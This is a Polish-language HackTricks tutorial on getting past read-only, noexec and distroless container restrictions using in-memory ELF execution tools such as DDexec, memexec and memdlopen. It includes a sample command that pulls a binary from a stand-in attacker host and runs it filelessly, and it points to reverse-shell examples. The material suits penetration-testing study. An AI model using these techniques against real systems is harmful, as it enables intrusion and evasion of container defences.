# <span class="translation-source-anchor" id="bypass-fs-protections-read-only--no-exec--distroless"></span>Obejście zabezpieczeń FS: tylko do odczytu / bez wykonywania / Distroless

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="videos"></span>Filmy

W poniższych filmach znajdziesz dokładniejsze omówienie technik wspomnianych na tej stronie:<sup>[[1]](#references)[[2]](#references)</sup>

- [**DEF CON 31 — badanie manipulacji pamięcią Linuksa na potrzeby ukrywania się i unikania wykrycia**](https://www.youtube.com/watch?v=poHirez8jk4).<sup>[[1]](#references)</sup>
- [**Ukryte włamania z DDexec-ng i dlopen() w pamięci — HackTricks Track 2023**](https://www.youtube.com/watch?v=VM_gjjiARaU).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="read-only--no-exec-scenario"></span>scenariusz tylko do odczytu / bez wykonywania

W kontenerze możesz zamontować główny system plików tylko do odczytu, ustawiając **`readOnlyRootFilesystem: true`** w kontekście zabezpieczeń.<sup>[[3]](#references)</sup> Na przykład:

<pre class="language-yaml"><code class="lang-yaml">apiVersion: v1
kind: Pod
metadata:
  name: alpine-pod
spec:
  containers:
  - name: alpine
    image: alpine
    securityContext:
<strong>      readOnlyRootFilesystem: true
</strong>    command: ["sh", "-c", "while true; do sleep 1000; done"]
</code></pre>

Główny system plików tylko do odczytu nie sprawia, że osobno zamontowane woluminy również są tylko do odczytu. Docker traktuje **`/dev/shm`** jako montowanie IPC, natomiast opcje tmpfs, takie jak `rw` i `noexec`, są ustawieniami konfiguracji środowiska uruchomieniowego; przed poleganiem na którymkolwiek z tych zachowań sprawdź opcje montowania kontenera docelowego.<sup>[[4]](#references)[[5]](#references)</sup>

> [!WARNING]
> Z perspektywy zespołu red team takie połączenie może utrudniać pobieranie i uruchamianie plików binarnych, które nie są już dostępne (na przykład backdoorów lub narzędzi do rekonesansu).<sup>[[4]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="easiest-bypass-scripts"></span>Najprostsze obejście: skrypty

Montowanie `noexec` blokuje bezpośrednie uruchamianie plików binarnych z tego montowania, ale interpreter nadal może odczytać i zinterpretować skrypt. Jeśli dostępne są `sh` lub `python`, możesz więc uruchomić skrypt powłoki albo skrypt Pythona za pomocą odpowiedniego interpretera.<sup>[[5]](#references)</sup>

Nie pomoże to, jeśli wymagane narzędzie samo jest plikiem binarnym.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="memory-bypasses"></span>Obejścia wykorzystujące pamięć

Gdy bezpośrednie uruchamianie z zamontowanej ścieżki jest zablokowane, jedną z możliwości jest załadowanie pliku ELF do pamięci i uruchomienie go ze ścieżki w pamięci. Omija to kontrolę `noexec` dla tego montowania, ale nie znosi innych ograniczeń jądra, uprawnień ani polityk.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="fd--exec-syscall-bypass"></span>Obejście przez deskryptor pliku i wywołanie systemowe exec

Jeśli środowisko uruchomieniowe skryptów ma dostęp do odpowiedniego interfejsu Linuksa, może utworzyć anonimowy deskryptor pliku oparty na pamięci RAM za pomocą **`memfd_create(2)`**, zapisać w nim bajty ELF, a następnie użyć mechanizmu uruchamiania opartego na deskryptorze pliku. Projekt [**fileless-elf-exec**](https://github.com/nnsee/fileless-elf-exec) generuje skompresowany kod w Pythonie, Perlu lub Ruby zakodowany w base64 na potrzeby tego procesu.<sup>[[6]](#references)[[7]](#references)</sup>

Projekt obecnie dokumentuje rozwiązania dla Pythona, Perla i Ruby; PHP lub Node wymagają innej techniki albo rozszerzenia specyficznego dla danego środowiska uruchomieniowego, więc brak generatora dla danego języka nie oznacza, że wykonywanie kodu w pamięci jest niemożliwe.<sup>[[6]](#references)[[12]](#references)</sup>

Zobacz [Bezdyskowe wykonywanie w Linuksie](../../../post-exploitation/linux-fileless-execution.md), aby zapoznać się z szerszym omówieniem wykonywania z plików anonimowych, powiązanych metod przygotowania oraz wykrywania i gromadzenia materiału do analizy kryminalistycznej.

> [!WARNING]
> Zwykły plik wykonywalny zapisany w **`/dev/shm`** nadal podlega ustawieniu **`noexec`** tego montowania; samo otwarcie go przez zwykły deskryptor pliku nie zmienia zasad montowania.<sup>[[5]](#references)</sup>
>
> Dokładna metoda wykonywania kodu z pamięci zależy również od środowiska uruchomieniowego, architektury, jądra i dostępnych uprawnień.<sup>[[6]](#references)[[7]](#references)[[12]](#references)</sup>

### DDexec / EverythingExec

[**DDexec / EverythingExec**](https://github.com/arget13/DDexec) zapisuje program wstępny i moduł ładujący w działającym procesie powłoki za pośrednictwem **`/proc/self/mem`**, a następnie przekazuje sterowanie temu kodowi.<sup>[[8]](#references)</sup>

Pozwala to procesowi załadować dostarczony plik binarny bez wcześniejszego umieszczania go w systemie plików umożliwiającym wykonywanie.<sup>[[8]](#references)</sup>

> [!TIP]
> **DDexec / EverythingExec** może ładować i **wykonywać** shellcode lub plik binarny z **pamięci**.<sup>[[8]](#references)</sup>

```bash
# Basic example
wget -O- https://attacker.com/binary.elf | base64 -w0 | bash ddexec.sh argv0 foo bar
```

Więcej informacji o tej technice znajdziesz na GitHubie lub tutaj:

{{#ref}}
ddexec.md
{{#endref}}

### MemExec

[**Memexec**](https://github.com/arget13/memexec) to implementacja DDexec działająca jako demon. Nasłuchuje on żądań zawierających argumenty i surowe bajty programu, tworzy proces potomny, który ładuje i uruchamia każdy program, a proces nadrzędny pozostawia jako serwer.<sup>[[9]](#references)</sup>

Repozytorium zawiera przykład użycia **memexec do wykonywania plików binarnych z powłoki zwrotnej PHP** w pliku [a.php](https://github.com/arget13/memexec/blob/main/a.php).<sup>[[9]](#references)</sup>

### Memdlopen

Podobnie jak DDexec, [**memdlopen**](https://github.com/arget13/memdlopen) to bezplikowa implementacja `dlopen()` dla obiektu współdzielonego lub programu. Plik README obecnie dokumentuje obsługę ARM64, sprawdź więc architekturę docelową przed użyciem.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="distroless-bypass"></span>Obejście ograniczeń Distroless

Szczegółowe wyjaśnienie, **czym tak naprawdę jest distroless**, kiedy się przydaje, kiedy nie oraz jak wpływa na działania po przejęciu kontenera, znajdziesz tutaj:

{{#ref}}
../../../containers-namespaces/container-security/distroless.md
{{#endref}}

### <span class="translation-source-anchor" id="what-is-distroless"></span>Czym jest distroless

Obrazy distroless zawierają tylko aplikację i jej zależności środowiska uruchomieniowego; oficjalne obrazy nie zawierają menedżerów pakietów, powłok ani innych programów dostępnych w standardowej dystrybucji Linuksa.<sup>[[11]](#references)</sup>

Ograniczenie obrazu środowiska uruchomieniowego do tych zależności zmniejsza ilość oprogramowania obecnego w środowisku produkcyjnym oraz zakres elementów, które trzeba skanować i śledzić.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-shell"></span>Powłoka zwrotna

W kontenerze distroless możesz **nie znaleźć `sh` ani `bash`** do uruchomienia zwykłej powłoki ani popularnych narzędzi, takich jak `ls`, `whoami` czy `id`.<sup>[[11]](#references)</sup>

> [!WARNING]
> Dlatego typowa powłoka zwrotna oparta na powłoce systemowej lub enumeracja za pomocą narzędzi może nie zadziałać.<sup>[[11]](#references)</sup>

Jeśli przejęta aplikacja zawiera środowisko uruchomieniowe języka (na przykład Python w aplikacji Flask lub Node.js w aplikacji Node), RCE może nadal umożliwić wykorzystanie tego środowiska do utworzenia kanału poleceń i inspekcji systemu za pomocą jego interfejsów API.<sup>[[11]](#references)[[12]](#references)</sup>

> [!TIP]
> Użyj dostępnego języka skryptowego, aby **zbadać system** za pomocą jego funkcji.<sup>[[12]](#references)</sup>

Jeśli nie ma zabezpieczeń **tylko do odczytu/bez wykonywania** , kanał poleceń może zapisać pliki binarne w zapisywalnym i wykonywalnym punkcie montowania, a następnie je uruchomić; najpierw sprawdź opcje montowania i uprawnienia.<sup>[[4]](#references)[[5]](#references)</sup>

> [!TIP]
> Jeśli takie zabezpieczenia są aktywne, skorzystaj z opisanych powyżej **technik wykonywania z pamięci** , o ile pozwalają na to środowisko uruchomieniowe, jądro i uprawnienia.<sup>[[6]](#references)[[8]](#references)[[10]](#references)</sup>

Przykłady **wykorzystania** podatności RCE do uzyskania **powłok zwrotnych** w językach skryptowych i uruchamiania plików binarnych z pamięci znajdziesz w [**DistrolessRCE**](https://github.com/carlospolop/DistrolessRCE).<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [DEF CON 31 — Eksploracja manipulacji pamięcią Linuksa na potrzeby ukrywania i unikania wykrycia](https://www.youtube.com/watch?v=poHirez8jk4)
- [2] [Ukryte włamania z DDexec-ng i dlopen() w pamięci — HackTricks Track 2023](https://www.youtube.com/watch?v=VM_gjjiARaU)
- [3] [Konfigurowanie kontekstu bezpieczeństwa dla poda lub kontenera](https://kubernetes.io/docs/tasks/configure-pod-container/security-context/)
- [4] [docker container run](https://docs.docker.com/reference/cli/docker/container/run)
- [5] [mount(8) — strona podręcznika systemu Linux](https://man7.org/linux/man-pages/man8/mount.8.html)
- [6] [fileless-elf-exec](https://github.com/nnsee/fileless-elf-exec)
- [7] [memfd_create(2) — strona podręcznika systemu Linux](https://man7.org/linux/man-pages/man2/memfd_create.2.html)
- [8] [DDexec](https://github.com/arget13/DDexec)
- [9] [memexec](https://github.com/arget13/memexec)
- [10] [memdlopen](https://github.com/arget13/memdlopen)
- [11] [GoogleContainerTools/distroless](https://github.com/GoogleContainerTools/distroless)
- [12] [DistrolessRCE](https://github.com/carlospolop/DistrolessRCE)

{{#include ../../../../banners/hacktricks-training.md}}
